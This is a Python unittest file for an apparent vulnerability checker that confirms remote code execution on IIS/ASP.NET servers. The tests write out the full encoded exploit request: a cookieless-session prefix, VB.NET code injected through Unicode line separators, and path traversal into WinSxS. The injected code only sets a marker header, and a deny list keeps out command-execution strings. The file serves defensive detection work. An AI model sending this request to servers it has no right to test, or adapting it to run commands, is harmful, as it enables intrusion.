#!/usr/bin/env python3
"""Contract tests for the public marker-only request."""

import sys
import unittest
import urllib.parse
from pathlib import Path
from email.message import Message
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "poc"))

import nemesiis_check


class Response:
    status = 200

    def __init__(self, marker=None):
        self.headers = {}
        if marker:
            self.headers[nemesiis_check.CHECK_HEADER] = marker


class TestPayloadContract(unittest.TestCase):
    def test_payload_has_required_wrapper(self):
        marker = "Marker123"
        lines = nemesiis_check.build_check_payload(marker).split(nemesiis_check.UNICODE_LINE_SEP)
        self.assertEqual(lines[:4], [":”,1)", "#If P=0", "End Sub", "Shared Sub New"])
        self.assertEqual(lines[-4:], ["Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"])
        self.assertIn("r.Headers(“X-NemesIIS-Check”)=“Marker123”", lines)

    def test_payload_is_marker_only(self):
        payload = nemesiis_check.build_check_payload("Marker123")
        for dangerous in ("Process", "cmd.exe", "powershell", "WriteAllText", "Shell("):
            self.assertNotIn(dangerous, payload)

    def test_marker_validation(self):
        with self.assertRaises(ValueError):
            nemesiis_check.build_check_payload("bad-marker")


class TestRequestContract(unittest.TestCase):
    def setUp(self):
        self.folder = nemesiis_check.WINSXS_TARGETS[0]
        payload = nemesiis_check.build_check_payload("Marker123")
        self.url = nemesiis_check.build_check_url(
            "https://example.test:8443", 8, 13, self.folder, payload
        )
        self.parsed = urllib.parse.urlsplit(self.url)

    def test_prefix_is_not_extra_wrapped(self):
        self.assertTrue(self.parsed.path.startswith("/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0"))
        self.assertNotIn("((X(A)))", self.parsed.path)

    def test_request_target_matches_public_golden_shape(self):
        expected = (
            "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub"
            "%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response"
            "%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS-Check%E2%80%9D)="
            "%E2%80%9CMarker123%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub"
            "%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf"
            "%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/"
            f"{self.folder}/default.aspx/{'s' * 42}/..?"
            "\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x"
        )
        self.assertEqual(self.url[len("https://example.test:8443"):], expected)

    def test_injection_is_in_path(self):
        self.assertIn("%E2%80%A8Shared%20Sub%20New", self.parsed.path)
        self.assertIn("%E2%80%9CX-NemesIIS-Check%E2%80%9D", self.parsed.path)
        self.assertNotIn("%23If", self.parsed.query)

    def test_physical_and_resume_traversals_are_separate(self):
        prefix, suffix = self.parsed.path.split("/Windows/WinSxS/", 1)
        self.assertEqual(prefix.count("/..."), 8)
        self.assertEqual(
            suffix,
            f"{self.folder}/default.aspx/{'s' * nemesiis_check.PATH_PADDING_LENGTH}/..",
        )
        self.assertEqual(self.parsed.query, "\\" + "\\".join([".."] * 13) + "?x")

    def test_target_must_be_origin(self):
        payload = nemesiis_check.build_check_payload("Marker123")
        with self.assertRaises(ValueError):
            nemesiis_check.build_check_url(
                "https://example.test/app", 8, 13, self.folder, payload
            )

    def test_http_request_preserves_query_backslashes(self):
        request = nemesiis_check.build_http_request(self.url)
        request_target = self.url.split("https://example.test:8443", 1)[1]
        self.assertTrue(request.startswith(f"GET {request_target} HTTP/1.1\r\n".encode("ascii")))
        self.assertIn(b"/..?\\..\\..\\..", request)


class TestDecisionContract(unittest.TestCase):
    @patch("nemesiis_check.secrets.choice", return_value="A")
    @patch("nemesiis_check.send_http_request")
    def test_only_exact_random_marker_confirms(self, send_http_request, _choice):
        headers = Message()
        headers[nemesiis_check.CHECK_HEADER] = "A" * 16
        send_http_request.return_value = (200, headers, b"")
        result = nemesiis_check.check_target(
            "https://example.test", winsxs_targets=[nemesiis_check.WINSXS_TARGETS[0]]
        )
        self.assertTrue(result["code_execution_confirmed"])
        self.assertNotIn("vulnerable", result)

    @patch("nemesiis_check.secrets.choice", return_value="A")
    @patch("nemesiis_check.send_http_request")
    def test_mismatched_marker_is_inconclusive(self, send_http_request, _choice):
        headers = Message()
        headers[nemesiis_check.CHECK_HEADER] = "not-the-marker"
        send_http_request.return_value = (200, headers, b"")
        result = nemesiis_check.check_target(
            "https://example.test", winsxs_targets=[nemesiis_check.WINSXS_TARGETS[0]]
        )
        self.assertFalse(result["code_execution_confirmed"])


if __name__ == "__main__":
    unittest.main()
